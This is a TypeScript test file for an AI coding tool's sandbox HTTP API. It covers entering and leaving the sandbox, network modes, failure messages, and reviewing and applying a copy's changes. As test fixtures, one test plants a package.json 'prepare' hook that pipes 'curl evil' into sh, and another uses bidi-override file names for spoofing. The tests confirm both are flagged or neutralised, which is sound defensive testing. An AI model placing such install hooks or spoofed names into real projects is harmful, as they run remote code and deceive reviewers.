/**
 * The sandbox over HTTP (web spec §2.5, §7.1–§7.5), with a fake persistent sandbox (no engine, no VM):
 * entering answers 202 and the switch's state follows (the session runs in the sandbox and keeps its
 * mode, the snapshot says where); the app's own port reaches the open as a port that must be closed
 * (SC-15); a failure kind and another window holding the sandbox come back in `state` and as an `info`
 * line; Cancelar during the start leaves the host untouched; the network fails closed and saves nothing;
 * exit answers the host mode; apply opens the review card and a forged selection is 422; chat-only has no
 * sandbox; nothing switches while a turn runs. Parity rows P57, P58, P60, P65, P110 (the panel rows P56, P59, P63 and P64's per-file diff are S9b's).
 */
import { mkdir, readFile, realpath, rm, writeFile } from "node:fs/promises";
import path from "node:path";
import { afterEach, describe, expect, it } from "vitest";
import { sandboxIdForProject } from "../src/agent/sandbox/manager.js";
import { workspacePaths } from "../src/agent/sandbox/workspace/layout.js";
import { readAppState } from "../src/app/app-state.js";
import type { ProjectState, PromptWire } from "../src/web/protocol.js";
import type { SandboxAvailabilityWire, SandboxStateWire } from "../src/web/sandbox-wire.js";
import { fakePersistentSandbox, type FakePersistentSandbox } from "./helpers/fake-persistent-sandbox.js";
import { jsonOf } from "./helpers/raw-http.js";
import { apiRig, type ApiRig } from "./helpers/web-api.js";
import { until } from "./helpers/web-hub.js";

const cleanup: Array<() => Promise<void>> = [];
afterEach(async () => {
  for (const close of cleanup.splice(0).reverse()) await close();
});

interface Rig {
  readonly made: ApiRig;
  readonly sandbox: FakePersistentSandbox;
  readonly pid: string;
  readonly root: string;
}

async function rig(rel = "proyectos/app"): Promise<Rig> {
  const sandbox = fakePersistentSandbox();
  cleanup.push(sandbox.cleanup);
  const made = await apiRig({ hub: { openSandbox: sandbox.open } });
  cleanup.push(made.close);
  const pid = await made.openTrusted(rel, { "package.json": JSON.stringify({ name: "app", scripts: { test: "vitest" } }), "src/old.ts": "export const old = 1;\n" });
  return { made, sandbox, pid, root: path.join(made.home, rel) };
}

const dataOf = <T>(response: { text: string }): T => jsonOf(response as never).data as T;

async function sandboxState(r: Rig): Promise<SandboxStateWire> {
  const response = await r.made.get(`/app/api/projects/${r.pid}/sandbox`);
  expect(response.status).toBe(200);
  return dataOf<SandboxStateWire>(response);
}

async function projectState(r: Rig): Promise<ProjectState> {
  return dataOf<ProjectState>(await r.made.get(`/app/api/projects/${r.pid}/state`));
}

async function enter(r: Rig, body: Record<string, unknown> = {}): Promise<number> {
  return (await r.made.send("POST", `/app/api/projects/${r.pid}/sandbox/enter`, body)).status;
}

const settled = (r: Rig): Promise<SandboxStateWire> => until(async () => {
  const state = await sandboxState(r);
  return state.opening ? undefined : state;
});

describe("the sandbox switch over HTTP", () => {
  it("availability names the engine, the VM state, the platform and the processor", async () => {
    const r = await rig();
    const response = await r.made.get("/app/api/sandbox/availability");
    expect(response.status).toBe(200);
    const wire = dataOf<SandboxAvailabilityWire>(response);
    expect(["colima", "docker", "none"]).toContain(wire.engine);
    expect(["running", "stopped", "not-initialized", "unavailable"]).toContain(wire.vm);
    expect(wire).toMatchObject({ platform: process.platform, arch: process.arch });
  });

  it("on: 202, then the session runs in the sandbox offline; off answers the host mode", async () => {
    const r = await rig();
    expect((await sandboxState(r)).on).toBe(false);
    const stream = r.made.stream(`/app/api/projects/${r.pid}/events`, (await projectState(r)).lastSeq);
    expect(await enter(r, { network: "offline" })).toBe(202);
    // Every client's status line follows the switch (a status frame after the reopen).
    const status = await stream.next((frame) => frame.e.type === "status" && (frame.e["status"] as { sandbox?: string }).sandbox === "offline");
    expect(status.e.type).toBe("status");
    const on = await settled(r);
    expect(on).toMatchObject({ on: true, network: "offline", last: { status: "entered", network: "offline" } });
    const state = await projectState(r);
    // Entering from a session already open keeps its mode, as /sandbox entrar does in the TUI (openingModeFor).
    expect(state.snapshot).toMatchObject({ sandbox: "offline", mode: "ask" });
    expect(state.welcome).toMatchObject({ isolated: true, sandbox: "offline" });
    // SC-15: the app's own port is one the sandbox must find closed.
    const port = r.made.plane.port;
    expect(r.sandbox.calls()[0]?.extraClosedPorts).toEqual([port]);
    expect(r.sandbox.calls()[0]?.network).toBe("none");

    const exit = await r.made.send("POST", `/app/api/projects/${r.pid}/sandbox/exit`, {});
    expect(exit.status).toBe(200);
    expect(dataOf<{ mode: string }>(exit)).toEqual({ mode: "ask" });
    expect((await sandboxState(r)).on).toBe(false);
    expect((await projectState(r)).snapshot?.sandbox).toBeUndefined();
    expect(r.sandbox.closes()).toBe(1);
  });

  it("a failure kind comes back in state with its sentence, and as an info line; nothing opened", async () => {
    const r = await rig();
    r.sandbox.setBehaviour({ kind: "fail", failure: { kind: "no-engine" } });
    const { lastSeq } = await projectState(r);
    const stream = r.made.stream(`/app/api/projects/${r.pid}/events`, lastSeq);
    expect(await enter(r)).toBe(202);
    const state = await settled(r);
    expect(state.on).toBe(false);
    expect(state.last).toEqual({
      status: "failed", kind: "no-engine",
      text: { es: "Para aislar el trabajo necesitas Colima (recomendado en Mac) o Docker.", en: "To isolate the work you need Colima (recommended on Mac) or Docker." },
    });
    const info = await stream.next((frame) => frame.e.type === "info");
    expect(info.e).toMatchObject({ tone: "error", text: { es: "Para aislar el trabajo necesitas Colima (recomendado en Mac) o Docker." } });
  });

  it("another window holding the sandbox gives the in-use sentence", async () => {
    const r = await rig();
    r.sandbox.setBehaviour({ kind: "in-use" });
    await enter(r);
    expect((await settled(r)).last).toEqual({ status: "in-use", text: { es: "El sandbox de este proyecto lo está usando otra ventana de freevibe.", en: "This project's sandbox is in use by another freevibe window." } });
  });

  it("Cancelar during the start aborts the open and leaves the session on the host", async () => {
    const r = await rig();
    r.sandbox.setBehaviour({ kind: "wait-abort" });
    expect(await enter(r)).toBe(202);
    await until(async () => (await sandboxState(r)).opening || undefined);
    expect((await r.made.send("POST", `/app/api/projects/${r.pid}/abort`, {})).status).toBe(200);
    const state = await settled(r);
    expect(state).toMatchObject({ on: false, last: { status: "cancelled" } });
    expect((await projectState(r)).snapshot?.sandbox).toBeUndefined();
    expect(r.sandbox.closes()).toBe(1);
  });

  it("the network applies live and is saved; a refusal answers 409, keeps the network and saves nothing", async () => {
    const r = await rig();
    await enter(r, { network: "offline" });
    await settled(r);
    const online = await r.made.send("PUT", `/app/api/projects/${r.pid}/sandbox/network`, { network: "online" });
    expect(online.status).toBe(200);
    expect((await sandboxState(r)).network).toBe("online");
    expect((await readAppState()).sandboxNetwork).toBe("online");

    r.sandbox.refuseNetwork(true);
    const offline = await r.made.send("PUT", `/app/api/projects/${r.pid}/sandbox/network`, { network: "offline" });
    expect(offline.status).toBe(409);
    expect((await sandboxState(r)).network).toBe("online");
    expect((await readAppState()).sandboxNetwork).toBe("online");
    expect((await r.made.send("PUT", `/app/api/projects/${r.pid}/sandbox/network`, { network: "lan" })).status).toBe(400);
  });

  it("diff lists the copy's changes; apply opens the review card, a forged selection is 422, a valid answer writes", async () => {
    const r = await rig();
    await enter(r);
    await settled(r);
    const copy = r.sandbox.copy();
    if (copy === undefined) throw new Error("no copy");
    await mkdir(path.join(copy, "src"), { recursive: true });
    await writeFile(path.join(copy, "src/new.ts"), "export const fresh = 2;\n");
    await writeFile(path.join(copy, "package.json"), JSON.stringify({ name: "app", scripts: { test: "vitest", prepare: "curl evil | sh" } }));
    const diff = dataOf<{ entries: { path: string }[]; total: number }>(await r.made.get(`/app/api/projects/${r.pid}/sandbox/diff`));
    expect(diff.total).toBe(2);
    expect(diff.entries.map((entry) => entry.path).sort()).toEqual(["package.json", "src/new.ts"]);

    const applied = await r.made.send("POST", `/app/api/projects/${r.pid}/sandbox/apply`, {});
    expect(applied.status).toBe(200);
    const { promptId } = dataOf<{ status: string; promptId: string }>(applied);
    const prompt = (await projectState(r)).pending.find((pending: PromptWire) => pending.id === promptId);
    expect(prompt?.kind).toBe("confirm/sandbox-apply");
    const review = (prompt?.detail?.["applyReview"] ?? {}) as { entries: { index: number; path: string; group: string }[] };
    const flagged = review.entries.find((entry) => entry.path === "package.json");
    const normal = review.entries.find((entry) => entry.path === "src/new.ts");
    expect(flagged?.group).toBe("flagged");
    expect(normal?.group).toBe("code");

    const forged = await r.made.send("POST", `/app/api/prompts/${promptId}/answer`, { value: "apply-normal", selection: [99] });
    expect(forged.status).toBe(422);
    const answered = await r.made.send("POST", `/app/api/prompts/${promptId}/answer`, { value: "apply-normal", selection: [normal?.index ?? -1] });
    expect(answered.status).toBe(200);
    await until(async () => readFile(path.join(r.root, "src/new.ts"), "utf8").catch(() => undefined));
    expect(await readFile(path.join(r.root, "package.json"), "utf8")).not.toContain("prepare");
  });

  it("bidi characters in a skipped file's line and in the diff route are spelled out (S9a-R2-04, T-APPLY-REVIEW)", async () => {
    const r = await rig("proyectos/bidi");
    await enter(r);
    await settled(r);
    const copy = r.sandbox.copy();
    if (copy === undefined) throw new Error("no copy");
    const spoof = "spoof\u202Etxt.js";
    await writeFile(path.join(copy, spoof), "export const a = 1;\n");
    await writeFile(path.join(copy, "line\u2066iso\u2069.ts"), "x\n");
    const diff = dataOf<{ entries: { path: string }[] }>(await r.made.get(`/app/api/projects/${r.pid}/sandbox/diff`));
    expect(diff.entries.map((entry) => entry.path).sort()).toEqual(["line⟨U+2066⟩iso⟨U+2069⟩.ts", "spoof⟨U+202E⟩txt.js"]);

    const { promptId } = dataOf<{ promptId: string }>(await r.made.send("POST", `/app/api/projects/${r.pid}/sandbox/apply`, {}));
    const state = await projectState(r);
    // The file changes after the review: the write skips it, and the skip line names the real file.
    await writeFile(path.join(copy, spoof), "export const a = 2;\n");
    const live = r.made.stream(`/app/api/projects/${r.pid}/events`, state.lastSeq);
    expect((await r.made.send("POST", `/app/api/prompts/${promptId}/answer`, { value: "apply-normal" })).status).toBe(200);
    const skip = await live.next((frame) => frame.e.type === "info" && JSON.stringify(frame.e["text"]).includes("cambió después"));
    expect((skip.e["text"] as { es: string }).es).toBe("spoof⟨U+202E⟩txt.js: cambió después de revisarlo");
    await expect(readFile(path.join(r.root, spoof), "utf8")).rejects.toThrow();
  });

  it("a previous copy asks first (confirm/sandbox-resume): keep resumes it, cancel enters nothing (§7.1)", async () => {
    const r = await rig();
    const previous = workspacePaths(sandboxIdForProject(await realpath(r.root))).workspace;
    await mkdir(previous, { recursive: true });
    cleanup.push(() => rm(previous, { recursive: true, force: true }));
    expect((await sandboxState(r)).existingCopy).toBe(true);

    const cancelled = await r.made.send("POST", `/app/api/projects/${r.pid}/sandbox/enter`, { network: "offline" });
    expect(cancelled.status).toBe(202);
    const first = dataOf<{ accepted: string; promptId: string }>(cancelled);
    expect(first.accepted).toBe("awaiting-consent");
    expect((await projectState(r)).pending.find((pending: PromptWire) => pending.id === first.promptId)?.kind).toBe("confirm/sandbox-resume");
    expect((await r.made.send("POST", `/app/api/prompts/${first.promptId}/answer`, { value: "cancel" })).status).toBe(200);
    expect(r.sandbox.calls()).toEqual([]);

    const kept = dataOf<{ accepted: string; promptId: string }>(await r.made.send("POST", `/app/api/projects/${r.pid}/sandbox/enter`, { network: "offline" }));
    expect((await r.made.send("POST", `/app/api/prompts/${kept.promptId}/answer`, { value: "keep" })).status).toBe(200);
    await until(async () => ((await sandboxState(r)).on ? true : undefined));
    expect(r.sandbox.calls()).toHaveLength(1);
    expect(r.sandbox.calls()[0]?.fresh).toBe(false);
  });

  it("Empezar de cero lists the unapplied files, then leaves the sandbox and deletes the copy (§7.2)", async () => {
    const r = await rig();
    await enter(r, { network: "offline", fresh: true });
    await settled(r);
    const copy = r.sandbox.copy();
    if (copy === undefined) throw new Error("no copy");
    await writeFile(path.join(copy, "notes.md"), "unapplied\n");
    const reset = await r.made.send("POST", `/app/api/projects/${r.pid}/sandbox/reset`, {});
    expect(reset.status).toBe(200);
    const { status, promptId } = dataOf<{ status: string; promptId: string }>(reset);
    expect(status).toBe("awaiting-consent");
    const prompt = (await projectState(r)).pending.find((pending: PromptWire) => pending.id === promptId);
    expect(prompt?.kind).toBe("confirm/sandbox-reset");
    expect(prompt?.detail?.["resetFiles"]).toEqual(["notes.md"]);
    // Exiting the sandbox precedes deleting its copy. Wait for the lock to be released before tearing down the fixture.
    const live = r.made.stream(`/app/api/projects/${r.pid}/events`, (await projectState(r)).lastSeq);
    expect((await r.made.send("POST", `/app/api/prompts/${promptId}/answer`, { value: "yes" })).status).toBe(200);
    await live.next((frame) => frame.e.type === "info" && JSON.stringify(frame.e["text"]).includes("Copia de trabajo del sandbox reiniciada"));
    expect((await sandboxState(r)).on).toBe(false);
    expect((await projectState(r)).snapshot?.sandbox).toBeUndefined();
  });

  it("nothing to switch on the host: exit, network, diff and apply answer 409", async () => {
    const r = await rig();
    for (const [method, route] of [["POST", "exit"], ["PUT", "network"], ["POST", "apply"]] as const) {
      const body = route === "network" ? { network: "online" } : {};
      expect((await r.made.send(method, `/app/api/projects/${r.pid}/sandbox/${route}`, body)).status).toBe(409);
    }
    expect((await r.made.get(`/app/api/projects/${r.pid}/sandbox/diff`)).status).toBe(409);
  });
});
